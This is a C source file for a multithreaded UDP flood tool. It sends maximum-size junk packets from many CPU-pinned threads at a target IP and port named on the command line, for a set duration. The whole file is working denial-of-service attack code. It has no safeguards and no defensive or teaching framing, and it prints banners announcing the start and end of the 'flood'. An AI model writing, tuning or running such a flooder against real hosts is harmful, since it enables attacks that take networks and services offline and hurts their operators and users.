#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <sched.h>
#include <fcntl.h>
#include <errno.h>
#include <time.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <sys/types.h>

#define MAX_PACKET_SIZE 65507
#define PAYLOAD_CHAR 0x41  // ASCII 'A'

typedef struct {
    char *ip;
    int port;
    int packet_size;
    int duration;
    int thread_id;
} FloodConfig;

volatile int keep_running = 1;

void pin_to_core(int core_id) {
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(core_id, &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
}

void* flood_thread(void *arg) {
    FloodConfig *cfg = (FloodConfig *)arg;
    pin_to_core(cfg->thread_id);

    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) {
        perror("socket");
        pthread_exit(NULL);
    }

    int sndbuf = 4 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    struct sockaddr_in target;
    memset(&target, 0, sizeof(target));
    target.sin_family = AF_INET;
    target.sin_port = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip, &target.sin_addr);

    char *packet = malloc(cfg->packet_size);
    memset(packet, PAYLOAD_CHAR, cfg->packet_size);

    while (keep_running) {
        // Unrolled loop for slight performance boost
        sendto(sock, packet, cfg->packet_size, 0, (struct sockaddr *)&target, sizeof(target));
        sendto(sock, packet, cfg->packet_size, 0, (struct sockaddr *)&target, sizeof(target));
        sendto(sock, packet, cfg->packet_size, 0, (struct sockaddr *)&target, sizeof(target));
        sendto(sock, packet, cfg->packet_size, 0, (struct sockaddr *)&target, sizeof(target));
    }

    free(packet);
    close(sock);
    pthread_exit(NULL);
}

int main(int argc, char *argv[]) {
    if (argc != 6) {
        fprintf(stderr, "Usage: %s <target_ip> <port> <packet_size> <threads> <duration_sec>\n", argv[0]);
        return 1;
    }

    FloodConfig cfg;
    cfg.ip = argv[1];
    cfg.port = atoi(argv[2]);
    cfg.packet_size = atoi(argv[3]);
    int threads = atoi(argv[4]);
    cfg.duration = atoi(argv[5]);

    if (cfg.packet_size <= 0 || cfg.packet_size > MAX_PACKET_SIZE) {
        fprintf(stderr, "Invalid packet size.\n");
        return 1;
    }

    pthread_t *tids = malloc(sizeof(pthread_t) * threads);
    FloodConfig *configs = malloc(sizeof(FloodConfig) * threads);

    printf("Flood starting: %s:%d | %d bytes | %d threads | %d seconds\n",
           cfg.ip, cfg.port, cfg.packet_size, threads, cfg.duration);

    for (int i = 0; i < threads; i++) {
        configs[i] = cfg;
        configs[i].thread_id = i;
        pthread_create(&tids[i], NULL, flood_thread, &configs[i]);
    }

    sleep(cfg.duration);
    keep_running = 0;

    for (int i = 0; i < threads; i++) {
        pthread_join(tids[i], NULL);
    }

    printf("Flood complete.\n");
    free(tids);
    free(configs);
    return 0;
}